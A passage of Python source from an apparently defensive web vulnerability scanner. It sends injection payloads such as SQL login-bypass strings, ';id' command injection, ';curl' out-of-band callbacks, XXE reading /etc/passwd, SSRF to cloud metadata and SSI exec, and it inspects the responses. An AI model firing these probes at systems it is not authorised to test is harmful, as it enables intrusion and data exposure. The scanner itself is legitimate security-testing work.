            for byp in ("' OR '1'='1'-- -", "' OR 1=1-- -", "' OR '1'='1"):
                if not bad_ok:
                    break
                yes = await self.client.send(ip.mutate(byp))
                if not yes.status:
                    continue
                ysig = _volatile_stripped_len(yes.text)
                new_cookie = yes.chain_set_cookie and not bad1.chain_set_cookie
                status_signal = (yes.first_status != bad1.first_status
                                 and yes.first_status not in _BLOCK_STATUS
                                 and yes.first_status < 500)
                if new_cookie or status_signal:
                    how = "new session cookie set" if new_cookie else \
                          f"first-hop status {bad1.first_status}->{yes.first_status}"
                    return [WebFinding("sqli", "critical", ip.base.url, ip.name,
                            f"auth-bypass SQLi: `{byp}` in '{ip.name}' authenticated ({how}, vs a bad "
                            f"login) — login bypass.", "login-bypass", 0.9, verified=True)]
                # weak signal: response-size difference only. Require a stable endpoint, a normal
                # (non-block, non-error) yes response, AND that the delta reproduces, then report
                # UNVERIFIED (size alone can be a WAF/validation page, not a real auth bypass).
                yes_ok = yes.first_status not in _BLOCK_STATUS and yes.first_status < 500
                if yes_ok and stable and not _close(ysig, b1) and abs(ysig - b1) > max(120, 0.2 * max(ysig, b1, 1)):
                    yes2 = await self.client.send(ip.mutate(byp))
                    y2 = _volatile_stripped_len(yes2.text)
                    if bool(yes2.status) and yes2.first_status not in _BLOCK_STATUS \
                            and yes2.first_status < 500 and abs(y2 - b1) > max(120, 0.2 * max(y2, b1, 1)):
                        return [WebFinding("sqli", "high", ip.base.url, ip.name,
                                f"possible auth-bypass SQLi: `{byp}` in '{ip.name}' changed the login "
                                f"response size (sig {b1}->{ysig}, reproduced {y2}) vs a bad login — "
                                f"needs a real login to confirm.", "login-bypass", 0.5, verified=False)]
        # time-based (control vs 5s sleep, confirmed twice)
        if self.time_checks and ip.kind in self.HEAVY_KINDS and base.elapsed_ms < 3000:
            for ctrl_p, slow_p in zip(_SQL_SLEEP["ctrl"], _SQL_SLEEP["slow"]):
                c = await self.client.send(ip.mutate(ip.original + ctrl_p))
                s = await self.client.send(ip.mutate(ip.original + slow_p))
                if s.elapsed_ms - c.elapsed_ms >= 3800:
                    s2 = await self.client.send(ip.mutate(ip.original + slow_p))
                    if s2.elapsed_ms - c.elapsed_ms >= 3800:
                        return [WebFinding("sqli", "high", ip.base.url, ip.name,
                                f"time-based: {slow_p} delayed the response "
                                f"{s.elapsed_ms - c.elapsed_ms:.0f}ms over control (confirmed 2x).",
                                "time-based", 0.85, verified=True)]
        return []

    # -- reflected XSS -------------------------------------------------------
    async def _xss(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in self.HEAVY_KINDS + ("header",):
            return []
        mark = self._canary()
        # QUOTE-FREE probes. The old payload ended with `"'>`; on a param that is ALSO SQLi-vulnerable
        # the single quote (') triggers a 500 SQL error, the canary never reflects, and reflected XSS
        # is silently MISSED (confirmed live on testasp Search.asp/tfSearch: current->500/no-reflect,
        # quote-free->200/reflected+unescaped). p1 packs svg AND img so a filter on one tag doesn't
        # hide the other; p2 breaks out of an attribute value using a DOUBLE quote only (SQL string
        # literals are single-quoted, so `"` does not trigger the SQL error that `'` does).
        probes = (f"{mark}<svg/onload=1><img src=x onerror=1>", f'{mark}"><svg/onload=1>')
        for payload in probes:
            r = await self.client.send(ip.mutate(payload))
            body = r.text or ""
            if mark not in body:
                continue
            # The canary can reflect MULTIPLE times — URL-encoded in nav hrefs (safe: %253Csvg) AND raw
            # in the page body (the actual XSS). body.find() would stop at the first (encoded) hit and
            # miss the raw one, so scan EVERY occurrence and flag if the markup survives UNESCAPED at any.
            start = 0
            while True:
                i = body.find(mark, start)
                if i < 0:
                    break
                start = i + 1
                near = body[i:i + 90]
                if ("<svg" in near or "<img" in near) and "&lt;" not in near:
                    ctx = self._xss_context(body, i)
                    if ctx in ("html-text", "javascript", "attribute"):
                        return [WebFinding("xss", "high", ip.base.url, ip.name,
                                f"reflected UNENCODED in {ctx} context (canary {mark}, injected markup "
                                f"survived). Confirm DOM execution with a browser.",
                                f"reflected-{ctx}", 0.8, verified=(ctx == "html-text"))]
        return []

    @staticmethod
    def _xss_context(body: str, i: int) -> str:
        pre = body[max(0, i - 120):i].lower()
        if pre.rfind("<script") > pre.rfind("</script"):
            return "javascript"
        if "<!--" in pre and "-->" not in pre:
            return "html-comment"
        if (pre.count('"') % 2 == 1) or (pre.count("'") % 2 == 1):
            return "attribute"
        return "html-text"

    # -- LFI / path traversal ------------------------------------------------
    async def _lfi(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in self.HEAVY_KINDS:
            return []
        for payload, sig in _LFI_PROBES:
            r = await self.client.send(ip.mutate(payload))
            if r.status and sig.search(r.text) and not sig.search(base.text or ""):
                return [WebFinding("lfi", "high", ip.base.url, ip.name,
                        f"file contents returned for payload {payload!r} — LFI/path-traversal confirmed.",
                        "file-read", 0.9, verified=True)]
        return []

    # -- SSTI ----------------------------------------------------------------
    async def _ssti(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in self.HEAVY_KINDS:
            return []
        if _SSTI_RESULT in (base.text or ""):
            return []                     # 9801447 already on the page → can't trust it
        for expr, engine in _SSTI_PROBES:
            r = await self.client.send(ip.mutate(expr))
            if r.status and _SSTI_RESULT in (r.text or "") and expr not in (r.text or ""):
                return [WebFinding("ssti", "high", ip.base.url, ip.name,
                        f"template injection: {expr} evaluated to {_SSTI_RESULT} ({engine}).",
                        "math-eval", 0.9, verified=True)]
        return []

    # -- command injection (time-based) --------------------------------------
    async def _cmdi(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        # In-band OS command injection (reflection-proof) — runs regardless of time_checks. Append a
        # shell separator + `id`; the output `uid=NN(name) gid=NN(...)` is produced ONLY by execution and
        # cannot appear from a mere reflection of the payload (which is just ';id'). This is the classic
        # DVWA /exec/ vuln that Burp finds trivially but our time-only detector missed when time_checks off.
        if ip.kind in self.HEAVY_KINDS:
            _IDRE = re.compile(r"uid=\d+\([^)]+\)\s*gid=\d+\(")
            base_id = bool(_IDRE.search(base.text or ""))
            for pay in (";id", "|id", "`id`", "$(id)", "%0aid", "&&id"):
                r = await self.client.send(ip.mutate(str(ip.original) + pay))
                if r.status and _IDRE.search(r.text or "") and not base_id:
                    ev = _IDRE.search(r.text or "").group(0)[:80]
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"OS command injection (in-band): payload {pay!r} executed `id` -> {ev}",
                            "in-band", 0.95, verified=True)]
        if not self.time_checks or ip.kind not in self.HEAVY_KINDS or base.elapsed_ms >= 3000:
            return []
        for payload in _CMD_TIME[:3]:
            s = await self.client.send(ip.mutate(ip.original + payload))
            if s.elapsed_ms - base.elapsed_ms >= 4200:
                s2 = await self.client.send(ip.mutate(ip.original + payload))
                if s2.elapsed_ms - base.elapsed_ms >= 4200:
                    return [WebFinding("rce", "critical", ip.base.url, ip.name,
                            f"OS command injection (time-based): {payload!r} delayed "
                            f"{s.elapsed_ms - base.elapsed_ms:.0f}ms (confirmed 2x).",
                            "time-based", 0.85, verified=True)]
        return []

    # -- server-side code injection (language eval, time-based) --------------
    async def _code_injection(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """PHP/Ruby/Perl/Python eval-sink injection — time-based blind. control(0s) vs slow(9s)
        differential isolates the injected sleep from network jitter; confirmed twice. Distinct from
        _cmdi (OS shell) and the SQL time-based check."""
        if not self.time_checks or ip.kind not in self.HEAVY_KINDS or base.elapsed_ms >= 3000:
            return []
        for ctrl_p, slow_p, lang in _CODE_SLEEP:
            c = await self.client.send(ip.mutate(ip.original + ctrl_p))
            s = await self.client.send(ip.mutate(ip.original + slow_p))
            if c.status and s.status and (s.elapsed_ms - c.elapsed_ms) >= 6000:
                c2 = await self.client.send(ip.mutate(ip.original + ctrl_p))
                s2 = await self.client.send(ip.mutate(ip.original + slow_p))
                if c2.status and s2.status and (s2.elapsed_ms - c2.elapsed_ms) >= 6000:
                    return [WebFinding("code_injection", "critical", ip.base.url, ip.name,
                            f"server-side code injection (time-based, {lang}): {slow_p!r} delayed "
                            f"{s.elapsed_ms - c.elapsed_ms:.0f}ms vs control (confirmed 2x).",
                            "time-based", 0.85, verified=True)]
        return []

    # -- open redirect -------------------------------------------------------
    async def _open_redirect(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in ("query", "body"):
            return []
        looks_urlish = str(ip.original).startswith(("http", "/")) or ip.name.lower() in _REDIRECT_PARAMS
        if not looks_urlish:
            return []
        mark = "agentic-oredir.example"
        for payload in (f"https://{mark}/", f"//{mark}/", f"https:/{mark}"):
            r = await self.client.send(ip.mutate(payload))
            loc = (r.headers or {}).get("location", "") or (r.headers or {}).get("Location", "")
            if mark in loc:
                return [WebFinding("open_redirect", "medium", ip.base.url, ip.name,
                        f"open redirect: {payload} -> Location: {loc[:90]}", "location-header", 0.85, verified=True)]
            if re.search(rf'(?:url=|location\.href\s*=|window\.location\s*=)\s*["\']?https?://{re.escape(mark)}',
                         r.text or "", re.I):
                return [WebFinding("open_redirect", "medium", ip.base.url, ip.name,
                        f"open redirect via client-side redirect to {mark}", "body-redirect", 0.7, verified=True)]
        return []

    # -- CRLF / HTTP response header injection --------------------------------
    async def _crlf(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in self.HEAVY_KINDS:
            return []
        for payload in ("%0d%0aX-Agentic-Crlf: 1", "\r\nX-Agentic-Crlf: 1",
                        "%E5%98%8A%E5%98%8DX-Agentic-Crlf: 1"):
            r = await self.client.send(ip.mutate(ip.original + payload))
            if any(k.lower() == "x-agentic-crlf" for k in (r.headers or {})):
                return [WebFinding("crlf", "high", ip.base.url, ip.name,
                        "HTTP response-header injection (CRLF): an injected header reached the response.",
                        "crlf", 0.9, verified=True)]
        return []

    # -- SSRF (in-band; blind via _oast) -------------------------------------
    async def _ssrf_inband(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in ("query", "body"):
            return []
        if ip.name.lower() not in _SSRF_PARAMS and not str(ip.original).startswith("http"):
            return []
        for tgt in ("http://169.254.169.254/latest/meta-data/",
                    "http://metadata.google.internal/computeMetadata/v1/instance/"):
            r = await self.client.send(ip.mutate(tgt))
            body = r.text or ""
            # The injected URL (e.g. ".../computeMetadata/...") is itself matched by _SSRF_META,
            # so a plain reflection of our payload would fire falsely. Remove every form of the
            # request URL from the haystack before matching — only genuinely fetched metadata
            # (real ami-id/instance-id values, not our own string) then survives.
            hay = body.replace(tgt, "")
            for enc in (_url.quote(tgt, safe=""), _url.quote(tgt), _url.quote_plus(tgt)):
                hay = hay.replace(enc, "")
            if r.status and _SSRF_META.search(hay):
                return [WebFinding("ssrf", "high", ip.base.url, ip.name,
                        f"SSRF: fetching {tgt} returned internal cloud-metadata content.",
                        "in-band", 0.85, verified=True)]
        return []

    # -- SSI injection -------------------------------------------------------
    async def _ssi(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in self.HEAVY_KINDS:
            return []
        # Reflection-proof oracle: a COMPUTED value the literal payload NEVER contains. A plain
        # reflection — or template comment-stripping — echoes the operands back but can never produce
        # their SUM; only genuine server-side #exec of `expr` does. (The old echo-mark oracle fired on
        # ANY endpoint that merely reflects input, e.g. testasp's mined params — 16 phantom SSI.)
        a, b = 916337, 82609
        expected = str(a + b)                          # 998946 — unforgeable by reflection
        r = await self.client.send(ip.mutate(f'<!--#exec cmd="expr {a} + {b}"-->'))
        body = r.text or ""
        if expected in body and str(a) not in body and str(b) not in body:
            return [WebFinding("ssi", "high", ip.base.url, ip.name,
                    f"SSI injection: an #exec directive was evaluated server-side "
                    f"(expr {a}+{b} returned {expected}).", "ssi-exec", 0.9, verified=True)]
        return []

    # -- LDAP / XPath injection (error-based) --------------------------------
    async def _ldap_xpath(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if ip.kind not in ("query", "body"):
            return []
        base_ldap = bool(_LDAP_ERRORS.search(base.text)) or bool(_XPATH_ERRORS.search(base.text))
        r = await self.client.send(ip.mutate(ip.original + "')(|(cn=*"))
        body = r.text or ""
        if _LDAP_ERRORS.search(body) and not base_ldap:
            return [WebFinding("ldap_injection", "high", ip.base.url, ip.name,
                    "LDAP injection: a filter error was triggered by the payload.", "error-based", 0.8, verified=True)]
        if _XPATH_ERRORS.search(body) and not base_ldap:
            return [WebFinding("xpath_injection", "high", ip.base.url, ip.name,
                    "XPath injection: an XPath error was triggered by the payload.", "error-based", 0.8, verified=True)]
        return []

    # -- HTTP Parameter Pollution -------------------------------------------
    async def _hpp(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Add a DUPLICATE of this parameter with a canary value. If the canary surfaces in the
        response, the server merged/selected the injected copy -> HTTP parameter pollution (a
        filter-bypass / logic-abuse surface). Guarded against the canary already being on the page."""
        if ip.kind not in ("query", "body"):
            return []
        b = ip.base
        if ip.kind == "body" and b.content_type != "form":
            return []
        canary = "hpp" + self._canary() + "z"
        ctl = "hpc" + self._canary() + "z"
        ctl_name = "z" + self._canary()
        if canary in (base.text or "") or ctl in (base.text or ""):
            return []

        def _with(extra_name, extra_val):
            if ip.kind == "query":
                p = _url.urlparse(b.url)
                pairs = _url.parse_qsl(p.query, keep_blank_values=True) + [(extra_name, extra_val)]
                return Request(method=b.method, url=p._replace(query=_url.urlencode(pairs)).geturl(),
                               headers=dict(b.headers), body=b.body, content_type=b.content_type)
            pairs = _url.parse_qsl(b.body or "", keep_blank_values=True) + [(extra_name, extra_val)]
            return Request(method=b.method, url=b.url, headers=dict(b.headers),
                           body=_url.urlencode(pairs), content_type="form")

        # CONTROL: append a DIFFERENTLY-NAMED param the app doesn't use. If it reflects, the page
        # echoes the raw URI / all params (canonical link, debug/404 echo), so a reflected duplicate
        # is NOT evidence of pollution — suppress to kill the echo-page false positive.
        cresp = await self.client.send(_with(ctl_name, ctl))
        if cresp.status and ctl in (cresp.text or ""):
            return []
        # real probe: DUPLICATE this param with the canary.
        r = await self.client.send(_with(ip.name, canary))
        if r.status and canary in (r.text or ""):
            return [WebFinding("http_parameter_pollution", "medium", ip.base.url, ip.name,
                    f"HTTP parameter pollution: a duplicate {ip.name}={canary} was reflected while a "
                    "differently-named control param was not — the server merged/selected the injected "
                    "copy.", "duplicate-param", 0.6, verified=True)]
        return []

    # -- XML injection ------------------------------------------------------
    async def _xml_injection(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Inject XML metacharacters. If the value lands in a server-side XML document, a
        structure-breaking payload yields an XML parser error; if it's reflected into an XML/HTML
        response, an injected element comes back UNESCAPED. Either confirms markup/XML injection."""
        if ip.kind not in self.HEAVY_KINDS:
            return []
        base_err = bool(_XML_ERRORS.search(base.text or ""))
        r = await self.client.send(ip.mutate(ip.original + "</foo>]]>><!--"))
        if r.status and _XML_ERRORS.search(r.text or "") and not base_err:
            return [WebFinding("xml_injection", "high", ip.base.url, ip.name,
                    "XML injection: metacharacters triggered an XML parser error — the value is "
                    "embedded in a server-side XML document.", "error-based", 0.8, verified=True)]
        tag = "axi" + self._canary()
        r2 = await self.client.send(ip.mutate(f"<{tag}>77</{tag}>"))
        r2ct = ""
        for k, v in (r2.headers or {}).items():
            if k.lower() == "content-type":
                r2ct = (v or "").lower()
        # Only meaningful in an XML response: in JSON/text/plain, '<' and '>' are ordinary chars
        # (false positive), and unescaped markup reflection in an HTML page is XSS's job (handled by
        # _xss with a proper context guard), not XML injection. So gate strictly on an XML content-type.
        if r2.status and "xml" in r2ct and f"<{tag}>77</{tag}>" in (r2.text or ""):
            return [WebFinding("xml_injection", "medium", ip.base.url, ip.name,
                    f"XML injection: an injected <{tag}> element was reflected UNESCAPED in an XML "
                    "response — the value is not entity-encoded.", "tag-reflection", 0.6, verified=True)]
        return []

    # -- email / SMTP header injection (OAST-blind) -------------------------
    async def _mail_header(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """For mail-context params, inject CRLF + a Bcc: to the OAST address. If the mailer honours
        the smuggled header, an out-of-band SMTP/HTTP callback proves email-header injection —
        confirmed ONLY by OAST (no false positive). Degrades to a no-op without an OAST server."""
        if ip.kind not in ("query", "body") or ip.name.lower() not in _MAIL_PARAMS:
            return []
        if not (self.oob and hasattr(self.oob, "new_payload")):
            return []
        try:
            token, cb = self.oob.new_payload()
            host = cb.split("//", 1)[-1].rstrip("/")
            await self.client.send(ip.mutate(ip.original + f"\r\nBcc: probe@{host}"))
            self._oast_pending.append((token, WebFinding(
                "mail_header_injection", "high", ip.base.url, ip.name,
                f"email/SMTP header injection: a CRLF-smuggled Bcc to the OAST address — callback "
                f"expected on token {token}.", "oast", 0.85, verified=True)))
        except Exception:
            pass
        return []

    # -- SSRF / blind via OAST ----------------------------------------------
    async def _oast(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        if not self.oob or not hasattr(self.oob, "new_payload") or ip.kind not in self.HEAVY_KINDS:
            return []
        try:
            token, cb = self.oob.new_payload()
        except Exception:
            return []
        # SSRF: full-URL replace;  blind-SQLi/cmdi: append callback-triggering payloads
        variants = [cb,
                    f"http://{cb.split('//', 1)[-1]}",
                    ip.original + f";curl {cb}",
                    ip.original + f"';exec master..xp_dirtree '//{cb.split('//',1)[-1]}/a'--"]
        for v in variants:
            await self.client.send(ip.mutate(v))
        # correlation happens later (collect all, check once) to avoid per-point sleeps
        self._oast_pending.append((token, WebFinding(
            "ssrf", "high", ip.base.url, ip.name,
            f"out-of-band callback expected on token {token} (SSRF/blind injection).",
            "oast", 0.9, verified=True)))
        return []

    # -- XXE (XML external entity) — in-band file read + blind OAST -----------
    async def _xxe(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """XXE is a per-ENDPOINT check (POST an XML body), not per-param — run once per URL. Sends
        an external-entity that reads a local file (in-band) and, if OAST is wired, one that calls
        back out-of-band (blind). Non-XML endpoints just echo/ignore the body -> no false positive."""
        key = ip.base.url.split("#")[0]
        if key in self._xxe_seen:
            return []
        self._xxe_seen.add(key)
        xml_headers = {**(ip.base.headers or {}), "Content-Type": "application/xml"}
        inband = ('<?xml version="1.0" encoding="UTF-8"?>\n'
                  '<!DOCTYPE data [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>\n'
                  '<data>&xxe;</data>')
        r = await self.client.send(Request(method="POST", url=ip.base.url,
                                           headers=xml_headers, body=inband))
        # base-page guard (like _lfi): only a NEW passwd/INI disclosure counts — a page that already
        # shows such text (a tutorial, a CTF hint, a control panel) must not become a false XXE.
        if r.status and _XXE_FILE_RE.search(r.text or "") and not _XXE_FILE_RE.search(base.text or ""):
            return [WebFinding("xxe", "critical", ip.base.url, ip.name or "<xml-body>",
                    "XXE: an external entity reading file:///etc/passwd was reflected in the response "
                    "(in-band XML external entity injection).", "in-band", 0.9, verified=True)]
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].rstrip("/")
                blind = ('<?xml version="1.0" encoding="UTF-8"?>\n'
                         f'<!DOCTYPE data [<!ENTITY xxe SYSTEM "http://{host}/xxe">]>\n'
                         '<data>&xxe;</data>')
                await self.client.send(Request(method="POST", url=ip.base.url,
                                               headers=xml_headers, body=blind))
                self._oast_pending.append((token, WebFinding(
                    "xxe", "critical", ip.base.url, ip.name or "<xml-body>",
                    f"blind XXE: external-entity callback expected on token {token}.",
                    "oast", 0.9, verified=True)))
            except Exception:
                pass
        return []

    # -- Host-header injection — reflection (redirect/body) + blind OAST ------
    async def _host_header(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Resend the request with a poisoned Host / X-Forwarded-Host. If the canary lands in the
        redirect Location or the body, the app trusts the Host header (password-reset poisoning,
        web-cache poisoning, routing). Per-URL (headers are request-wide) — run once per URL."""
        key = ip.base.url.split("#")[0]
        if key in self._hosthdr_seen:
            return []
        self._hosthdr_seen.add(key)
        canary = f"evil{self._canary()}.example"
        for hdr in ("Host", "X-Forwarded-Host"):
            # DON'T follow redirects: the canary host does not resolve, so following it would error
            # (status 0) and discard the 302's Location — exactly where host poisoning shows up.
            r = await self.client.send(Request(
                method=ip.base.method, url=ip.base.url,
                headers={**(ip.base.headers or {}), hdr: canary},
                body=ip.base.body, content_type=ip.base.content_type),
                follow_redirects=False)
            low = {k.lower(): v for k, v in (r.headers or {}).items()}
            if canary in low.get("location", ""):
                return [WebFinding("host_header_injection", "high", ip.base.url, hdr,
                        f"Host-header injection: a poisoned {hdr}: {canary} was reflected into the "
                        f"redirect Location — password-reset / cache poisoning.", "redirect-reflection",
                        0.85, verified=True)]
            if canary in (r.text or ""):
                # body reflection is often a harmless self-referential canonical/og:url/base-href —
                # report it TENTATIVE (needs a real password-reset/cache-key sink to confirm).
                return [WebFinding("host_header_injection", "medium", ip.base.url, hdr,
                        f"Host-header injection (tentative): a poisoned {hdr}: {canary} was reflected "
                        f"into the response body — often a self-referential URL; confirm it reaches a "
                        f"password-reset link or a cache key.", "body-reflection", 0.5, verified=False)]
        if self.oob and hasattr(self.oob, "new_payload"):
            try:
                token, cb = self.oob.new_payload()
                host = cb.split("//", 1)[-1].rstrip("/")
                await self.client.send(Request(
                    method=ip.base.method, url=ip.base.url,
                    headers={**(ip.base.headers or {}), "X-Forwarded-Host": host},
                    body=ip.base.body, content_type=ip.base.content_type))
                self._oast_pending.append((token, WebFinding(
                    "host_header_injection", "high", ip.base.url, "X-Forwarded-Host",
                    f"blind host-header/routing callback expected on token {token}.",
                    "oast", 0.85, verified=True)))
            except Exception:
                pass
        return []

    # -- web cache poisoning (unkeyed header reflection) --------------------
    async def _cache_poison(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """Send an UNKEYED forwarding header (X-Forwarded-Host, X-Original-URL, …) carrying a canary.
        If it is reflected into the response AND a cache sits in front (X-Cache / CF-Cache-Status /
        Age), the poisoned value can be served to other users = web cache poisoning. Reflection with
        no cache indicator is reported lower (unkeyed-input reflection to confirm). Per-URL."""
        key = ip.base.url.split("#")[0]
        if key in self._cache_seen:
            return []
        self._cache_seen.add(key)
        canary = f"cp{self._canary()}.example"
        for hdr in _CACHE_HEADERS:
            r = await self.client.send(Request(
                method=ip.base.method, url=ip.base.url,
                headers={**(ip.base.headers or {}), hdr: canary},
                body=ip.base.body, content_type=ip.base.content_type))
            if not r.status or canary not in (r.text or "") or canary in (base.text or ""):
                continue
            low = {k.lower(): v for k, v in (r.headers or {}).items()}
            cached = any(k in low for k in ("x-cache", "cf-cache-status", "age", "x-cache-hits",
                                            "x-varnish", "fastly-debug-digest")) \
                or "public" in low.get("cache-control", "").lower()
            if cached:
                return [WebFinding("web_cache_poisoning", "high", ip.base.url, hdr,
                        f"web cache poisoning: unkeyed {hdr}: {canary} was reflected into a CACHEABLE "
                        f"response (cache headers present) — poisons the entry for other users.",
                        "unkeyed-header", 0.75, verified=True)]
            return [WebFinding("web_cache_poisoning", "medium", ip.base.url, hdr,
                    f"unkeyed {hdr}: {canary} was reflected into the response — if the cache keys on "
                    f"this header it is poisonable (no cache indicator seen here).", "unkeyed-header",
                    0.5, verified=False)]
        return []

    async def correlate_oast(self, wait_s: float = 4.0, budget_s: float = 12.0) -> list[WebFinding]:
        """Check the OAST server for all injected tokens (Collaborator pattern). Each check may be a
        network/SSH round-trip to the collaborator, so with many pending tokens and a slow OOB this
        loop can stall — bound it with a wall-clock budget so a slow collaborator degrades OAST
        coverage gracefully instead of hanging the whole scan (the deterministic findings are already
        computed by the time we get here)."""
        if not self._oast_pending or not self.oob or not hasattr(self.oob, "check"):
            return []
        import time as _time
        await asyncio.sleep(wait_s)
        hits = []
        deadline = _time.monotonic() + budget_s
        for token, finding in self._oast_pending:
            if _time.monotonic() > deadline:
                logger.warning("[web_audit] OAST correlation hit its %ss budget with %d tokens left "
                               "unchecked (slow collaborator) — returning what we have.", budget_s,
                               len(self._oast_pending) - len(hits))
                break
            try:
                if self.oob.check(token):
                    hits.append(finding)
            except Exception:
                pass
        return hits

    # -- NoSQL injection: error → boolean differential -----------------------
    async def _nosql(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """NoSQL (Mongo/Couch/…) injection via value mutation: a NoSQL parser error, or a
        boolean differential between an always-true and always-false operator injection."""
        if ip.kind not in self.HEAVY_KINDS or not base.status:
            return []
        base_has_err = bool(_NOSQL_ERRORS.search(base.text))
        base_sig = _volatile_stripped_len(base.text)
        # error-based: characters that break a NoSQL query/JSON operator context.
        for ch in ("'", '"', "\\", "{", "[", "');", '"}]'):
            r = await self.client.send(ip.mutate(ip.original + ch))
            if r.status and not base_has_err and _NOSQL_ERRORS.search(r.text) and not _SQL_ERRORS.search(r.text):
                m = _NOSQL_ERRORS.search(r.text)
                return [WebFinding("nosql_injection", "high", ip.base.url, ip.name,
                        f"error-based: appending {ch!r} produced a NoSQL/driver error: "
                        f"'{m.group(0)[:90]}'.", "nosql-error", 0.85, verified=True)]
        # boolean-based: string-context operator injection (works even with no error surfaced).
        if base_sig > 200:
            def _nb_hit(rt, rf):
                # both probes must be genuine — a 429/403/WAF page on EITHER side is block/rate-limit
                # noise, not operator logic (the same root cause as the SQLi phantom on brokencrystals).
                if not (rt.status and rf.status) or self._blocked(rt) or self._blocked(rf):
                    return False
                st, sf = _volatile_stripped_len(rt.text), _volatile_stripped_len(rf.text)
                return (rt.status == base.status and rf.status == base.status and _close(st, base_sig)
                        and not _close(st, sf) and abs(st - sf) > max(48, 0.03 * max(st, sf, 1)))
            # (true, false, CONFIRM-true, CONFIRM-false) — a differently-VALUED confirm pair (7/8) must
            # ALSO show the pattern, else the first diff is content-driven, not operator logic. This
            # kills the same phantom-injection FP the SQLi check had (the /manifest.json boolean NoSQL).
            for t_suf, f_suf, ct, cf in (
                    ("' || '1'=='1", "' || '1'=='2", "' || '7'=='7", "' || '7'=='8"),
                    ('" || "1"=="1', '" || "1"=="2', '" || "7"=="7', '" || "7"=="8'),
                    ("'||'1'=='1'||'", "'||'1'=='2'||'", "'||'7'=='7'||'", "'||'7'=='8'||'")):
                rt = await self.client.send(ip.mutate(ip.original + t_suf))
                rf = await self.client.send(ip.mutate(ip.original + f_suf))
                if not _nb_hit(rt, rf):
                    continue
                rct = await self.client.send(ip.mutate(ip.original + ct))
                rcf = await self.client.send(ip.mutate(ip.original + cf))
                if not _nb_hit(rct, rcf):
                    logger.debug(f"[web_audit] boolean NoSQL on {ip.name} NOT confirmed by 7/8 pair "
                                 f"— discarding as content-driven false positive")
                    continue
                st, sf = _volatile_stripped_len(rt.text), _volatile_stripped_len(rf.text)
                return [WebFinding("nosql_injection", "high", ip.base.url, ip.name,
                        f"boolean-diff: TRUE({t_suf})~baseline(sig={st}~{base_sig}) but "
                        f"FALSE({f_suf}) differs (sig={sf}), confirmed with a 2nd operator pair — "
                        f"NoSQL operator injection.", "nosql-boolean", 0.8, verified=True)]
        return []

    # -- CSRF: state-changing POST form with no anti-CSRF token --------------
    async def _csrf(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """A state-changing POST form that carries NO anti-CSRF token is CSRF-prone. Evaluated once
        per form; reported tentative (verified=False) unless the app also sets a session cookie
        without SameSite protection (which makes cross-site submission actually work)."""
        b = ip.base
        if b.method != "POST" or b.content_type != "form" or not b.body:
            return []
        key = (b.url, b.method)
        if key in self._csrf_seen:
            return []
        self._csrf_seen.add(key)
        # does ANY field on this form look like an anti-CSRF token?
        fields = [k for k, _ in _url.parse_qsl(b.body, keep_blank_values=True)]
        if any(_CSRF_TOKEN_FIELD.search(f or "") for f in fields):
            return []
        # a custom-header requirement (X-Requested-With / X-CSRF-*) also mitigates simple CSRF.
        if any(h.lower() in ("x-requested-with", "x-csrf-token", "x-xsrf-token") for h in (b.headers or {})):
            return []
        # SameSite hardening on the session cookie downgrades the risk from real to tentative.
        setck = (base.headers.get("Set-Cookie", "") if base.headers else "")
        cookie_was_set = bool(getattr(base, "chain_set_cookie", False)) or bool(setck)
        samesite_hardened = re.search(r"samesite\s*=\s*(strict|lax)", setck or "", re.I)
        if cookie_was_set and not samesite_hardened:
            return [WebFinding("csrf", "medium", b.url, ",".join(fields[:6]),
                    "state-changing POST form has no anti-CSRF token and the session cookie is set "
                    "without SameSite=Strict/Lax — cross-site forged submission is likely.",
                    "missing-csrf-token", 0.7, verified=False)]
        return [WebFinding("csrf", "low", b.url, ",".join(fields[:6]),
                "state-changing POST form has no visible anti-CSRF token field (confirm the session "
                "cookie's SameSite and any header/origin checks before exploiting).",
                "missing-csrf-token", 0.5, verified=False)]

    async def _mass_assign(self, ip: InsertionPoint, base: Response) -> list[WebFinding]:
        """API mass assignment (OWASP API3): ADD privileged fields the client shouldn't control
        (role/is_admin/isAdmin/…) to a JSON body. If the server accepts + reflects an injected
        privilege field that was absent from the baseline, it likely bound it into the object. An
        echo-API false positive is filtered by ALSO injecting a random control field: if that random
        field is reflected too, the app just echoes the body, so nothing is flagged. Once per request."""
        b = ip.base
        if b.content_type != "json" or ip.kind != "body" or not b.body:
            return []
        rk = (b.method, b.url.split("#")[0])
        if rk in self._massassign_seen:
            return []
        self._massassign_seen.add(rk)
        try:
            obj = json.loads(b.body)
        except Exception:
            return []
        if not isinstance(obj, dict):
            return []
        priv = {"role": "admin", "is_admin": True, "isAdmin": True, "admin": True, "is_staff": True,
                "is_superuser": True, "verified": True, "email_verified": True, "account_balance": 999999}
        inj = {k: v for k, v in priv.items() if k not in obj}
        if not inj:
            return []
        ctrl = "zz" + self._canary() + "zz"          # random field the app cannot know / bind
        body2 = dict(obj)
        body2.update(inj)
        body2[ctrl] = "c" + self._canary()
        resp = await self.client.send(Request(method=b.method, url=b.url, headers=dict(b.headers),
                                              body=json.dumps(body2), content_type="json"))
        if not resp.status:
            return []
        rt, bt = resp.text or "", base.text or ""
